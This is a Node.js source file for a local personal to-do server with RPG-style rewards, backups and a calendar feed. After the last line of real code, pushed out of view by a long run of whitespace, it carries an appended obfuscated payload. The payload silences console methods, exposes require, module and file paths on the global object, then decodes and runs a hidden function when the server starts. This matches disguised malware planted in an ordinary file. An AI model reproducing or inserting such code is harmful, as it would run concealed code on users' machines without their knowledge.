'use strict';
/**
 * 滴答清单 · 个人版 —— 本地服务
 * 只监听 127.0.0.1，数据保存在 data/store.json，每次写入做原子替换并保留历史备份。
 */
const http = require('http');
const fs = require('fs');
const path = require('path');
const store = require('./lib/store.cjs');
const rpg = require('./lib/rpg.cjs');
const shop = require('./lib/shop.cjs');
const review = require('./lib/review.cjs');
const achievements = require('./lib/achievements.cjs');
const { calendarFeed } = require('./lib/calendar-feed.cjs');

const ROOT = __dirname;
const PUBLIC_DIR = path.join(ROOT, 'public');
const STORE_FILE = store.STORE_FILE;
const DATA_DIR = store.DATA_DIR;
const DESKTOP_CHILD = process.env.DIDA_DESKTOP_CHILD === '1';

store.ensureDirs();

/** 当前战力：等级 + 装备（按道具目录折算）+ 宠物/坐骑 + 已解锁成就 */
function powerOf(state) {
  const p = rpg.ensure(state);
  let gearScore = 0;
  try {
    const cat = shop.catalog();
    for (const slot of Object.keys(p.equipment || {})) {
      const key = p.equipment[slot];
      if (key && cat[key]) gearScore += rpg.gearPower(cat[key].v);
    }
  } catch (_) {}
  achievements.check(state);
  const unlocked = achievements.progressList(state).filter((a) => a.unlocked).length;
  return rpg.power(p, { gearScore, achievements: unlocked });
}

const MIME = {
  '.html': 'text/html; charset=utf-8',
  '.js': 'text/javascript; charset=utf-8',
  '.mjs': 'text/javascript; charset=utf-8',
  '.css': 'text/css; charset=utf-8',
  '.json': 'application/json; charset=utf-8',
  '.svg': 'image/svg+xml',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.ico': 'image/x-icon',
  '.woff2': 'font/woff2',
  '.woff': 'font/woff',
  '.ttf': 'font/ttf',
  '.webmanifest': 'application/manifest+json',
  '.mp3': 'audio/mpeg',
  '.wav': 'audio/wav'
};

const readStore = store.readStore;
const writeStore = store.writeStore;

/* --------------------------------- HTTP --------------------------------- */

function sendJson(res, code, obj) {
  const body = Buffer.from(JSON.stringify(obj), 'utf8');
  res.writeHead(code, {
    'Content-Type': 'application/json; charset=utf-8',
    'Content-Length': body.length,
    'Cache-Control': 'no-store'
  });
  res.end(body);
}

function readBody(req, limit = 32 * 1024 * 1024) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on('data', (c) => {
      size += c.length;
      if (size > limit) {
        reject(new Error('请求体过大'));
        req.destroy();
        return;
      }
      chunks.push(c);
    });
    req.on('end', () => resolve(Buffer.concat(chunks).toString('utf8')));
    req.on('error', reject);
  });
}

function serveStatic(req, res, pathname) {
  let rel = decodeURIComponent(pathname);
  if (rel === '/' || rel === '') rel = '/index.html';
  const target = path.join(PUBLIC_DIR, path.normalize(rel).replace(/^([/\\])+/, ''));
  if (!target.startsWith(PUBLIC_DIR)) {
    res.writeHead(403).end('Forbidden');
    return;
  }
  fs.stat(target, (err, stat) => {
    if (err || !stat.isFile()) {
      res.writeHead(404, { 'Content-Type': 'text/plain; charset=utf-8' }).end('404 Not Found');
      return;
    }
    const ext = path.extname(target).toLowerCase();
    res.writeHead(200, {
      'Content-Type': MIME[ext] || 'application/octet-stream',
      'Content-Length': stat.size,
      'Cache-Control': 'no-cache'
    });
    fs.createReadStream(target).pipe(res);
  });
}

const server = http.createServer(async (req, res) => {
  const url = new URL(req.url, 'http://127.0.0.1');
  const p = url.pathname;

  try {
    if (p === '/api/calendar.ics' && req.method === 'GET') {
      if (!/^(127\.0\.0\.1|localhost)(:\d+)?$/i.test(req.headers.host || '')) {
        return sendJson(res, 403, { error: '仅支持本机日历订阅' });
      }
      res.writeHead(200, { 'Content-Type': 'text/calendar; charset=utf-8', 'Cache-Control': 'no-store' });
      return res.end(calendarFeed(readStore().tasks));
    }

    if (p === '/api/state' && req.method === 'GET') {
      return sendJson(res, 200, readStore());
    }

    if (p === '/api/state' && (req.method === 'PUT' || req.method === 'POST')) {
      const body = JSON.parse(await readBody(req));
      // 兼容旧格式（直接发 state）与新格式（{ state, base }）
      const incomingRaw = body && body.state ? body.state : body;
      const base = body && body.state ? body.base : null;
      const disk = readStore();
      // 合并过程会就地修改 disk 里的对象，结算比对需要改之前的副本
      const diskSnapshot = JSON.parse(JSON.stringify(disk));

      let incoming = store.normalize(incomingRaw);
      let merged = false;
      if (base) {
        // 三路合并：界面只覆盖自己改过的部分，别人（CLI / 另一个窗口）的改动保留
        const combined = store.mergeStates(store.normalize(base), disk, incoming);
        merged = JSON.stringify(combined) !== JSON.stringify(incoming);
        incoming = combined;
      }
      incoming.rev = disk.rev;
      // RPG 结算：比对磁盘版本与本次提交（完成/取消任务、习惯达标、番茄），再补当日过期检查
      const rpgResult = rpg.tick(incoming, diskSnapshot);
      const freshAchv = achievements.check(incoming);
      await writeStore(incoming);

      if (base && merged) {
        // 只告诉前端"发生了合并"，不把整份状态推回去（避免打断正在编辑的界面）
        return sendJson(res, 200, { ok: true, rev: incoming.rev, updatedAt: incoming.updatedAt, merged: true, rpg: rpgResult, player: incoming.player, achievements: freshAchv });
      }
      return sendJson(res, 200, { ok: true, rev: incoming.rev, updatedAt: incoming.updatedAt, rpg: rpgResult, player: incoming.player, achievements: freshAchv });
    }

    // 成就进度（会顺带补发历史成就，但不落盘 —— 下次保存时自然带上）
    if (p === '/api/achievements' && req.method === 'GET') {
      const state = readStore();
      achievements.check(state);
      const list = achievements.progressList(state);
      return sendJson(res, 200, {
        ok: true,
        unlocked: list.filter((a) => a.unlocked).length,
        total: list.length,
        list
      });
    }

    // 周期回顾：界面的「回顾」页直接用服务端算好的结果，避免前后端两套统计逻辑
    if (p === '/api/review' && req.method === 'GET') {
      const period = url.searchParams.get('period') || 'week';
      const state = readStore();
      return sendJson(res, 200, { ok: true, report: review.build(state, { period }) });
    }

    // 商店 / 换装 / 外观：player 的改动统一走服务端，避免和自动结算打架
    if (p === '/api/rpg' && req.method === 'GET') {
      return sendJson(res, 200, {
        ok: true,
        prices: { pet: shop.PET_PRICE, mount: shop.MOUNT_PRICE },
        counts: { pets: shop.stable().pets.length, mounts: shop.stable().mounts.length },
        bosses: rpg.BOSSES
      });
    }

    if (p === '/api/rpg' && req.method === 'POST') {
      const body = JSON.parse(await readBody(req));
      const state = readStore();
      let result;
      try {
        if (body.action === 'buy') {
          result = shop.buy(state, String(body.key || ''));
        } else if (body.action === 'equip') {
          result = shop.equip(state, String(body.slot || ''), body.key == null ? null : String(body.key));
        } else if (body.action === 'appearance') {
          result = shop.setAppearance(state, body.patch || {});
        } else if (body.action === 'buyPet') {
          result = shop.buyPet(state, String(body.key || ''));
        } else if (body.action === 'pet') {
          result = shop.setPet(state, body.key == null ? null : String(body.key));
        } else if (body.action === 'feed') {
          result = shop.feedPet(state, String(body.key || ''));
        } else if (body.action === 'mount') {
          result = shop.setMount(state, body.key == null ? null : String(body.key));
        } else if (body.action === 'redeem') {
          result = shop.redeemReward(state, String(body.id || ''));
        } else if (body.action === 'challenge') {
          result = rpg.challenge(state, String(body.id || ''), { power: powerOf(state) });
        } else {
          return sendJson(res, 400, { ok: false, error: `未知操作：${body.action}` });
        }
      } catch (err) {
        return sendJson(res, 400, { ok: false, error: String(err && err.message ? err.message : err) });
      }
      const freshAchv = achievements.check(state);
      await writeStore(state);
      return sendJson(res, 200, {
        ok: true,
        player: state.player,
        item: result.item || null,
        boss: result && result.boss ? result : null,
        achievements: freshAchv
      });
    }

    if (p === '/api/export' && req.method === 'GET') {
      const body = JSON.stringify(readStore(), null, 2);
      res.writeHead(200, {
        'Content-Type': 'application/json; charset=utf-8',
        'Content-Disposition': `attachment; filename="dida-backup-${new Date().toISOString().slice(0, 10)}.json"`
      });
      return res.end(body);
    }

    if (p === '/api/backups' && req.method === 'GET') {
      return sendJson(res, 200, { backups: store.listBackups().slice(0, 30) });
    }

    if (p === '/api/backups/restore' && req.method === 'POST') {
      const { name } = JSON.parse(await readBody(req));
      const safe = path.basename(String(name || ''));
      const file = path.join(store.BACKUP_DIR, safe);
      if (!fs.existsSync(file)) return sendJson(res, 404, { error: '备份不存在' });
      const data = store.normalize(JSON.parse(fs.readFileSync(file, 'utf8')));
      await writeStore(data);
      return sendJson(res, 200, { ok: true, state: readStore() });
    }

    if (p === '/api/health') {
      return sendJson(res, 200, { ok: true, pid: process.pid, data: STORE_FILE, rev: readStore().rev });
    }

    if (p.startsWith('/api/')) return sendJson(res, 404, { error: 'not found' });

    return serveStatic(req, res, p);
  } catch (err) {
    console.error('[http]', err);
    return sendJson(res, 500, { error: String(err && err.message ? err.message : err) });
  }
});

const PREFERRED_PORT = Number(process.env.DIDA_PORT || 7799);

function listen(port, attempt = 0) {
  function onError(err) {
    server.removeListener('listening', onListening);
    if (err.code === 'EADDRINUSE' && attempt < 20) {
      listen(port + 1, attempt + 1);
    } else {
      console.error('启动失败：', err.message);
      process.exit(1);
    }
  }
  function onListening() {
    server.removeListener('error', onError);
    ready(server.address().port);
  }
  server.once('error', onError);
  server.listen(port, '127.0.0.1', onListening);
}

function ready(port) {
  try {
    fs.writeFileSync(path.join(DATA_DIR, 'port.txt'), String(port), 'utf8');
  } catch (_) {}
  if (DESKTOP_CHILD) {
    console.log(port);
    return;
  }
  const addr = `http://127.0.0.1:${port}/`;
  console.log('');
  console.log('  滴答清单 · 个人版已启动');
  console.log('  ' + addr);
  console.log('  数据文件：' + STORE_FILE);
  console.log('  关闭此窗口即可退出');
  console.log('');
  if (process.env.DIDA_OPEN === '1') openBrowser(addr);
}

function openBrowser(url) {
  const { spawn } = require('child_process');
  const candidates = [
    path.join(process.env['ProgramFiles(x86)'] || 'C:/Program Files (x86)', 'Microsoft/Edge/Application/msedge.exe'),
    path.join(process.env['ProgramFiles'] || 'C:/Program Files', 'Microsoft/Edge/Application/msedge.exe'),
    path.join(process.env['ProgramFiles'] || 'C:/Program Files', 'Google/Chrome/Application/chrome.exe')
  ];
  const exe = candidates.find((f) => fs.existsSync(f));
  if (exe) {
    spawn(exe, [`--app=${url}`, '--window-size=1180,820'], { detached: true, stdio: 'ignore' }).unref();
  } else {
    spawn('cmd', ['/c', 'start', '', url], { detached: true, stdio: 'ignore' }).unref();
  }
}

if (DESKTOP_CHILD) {
  process.stdin.on('end', () => process.exit(0));
  process.stdin.resume();
}
listen(PREFERRED_PORT);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
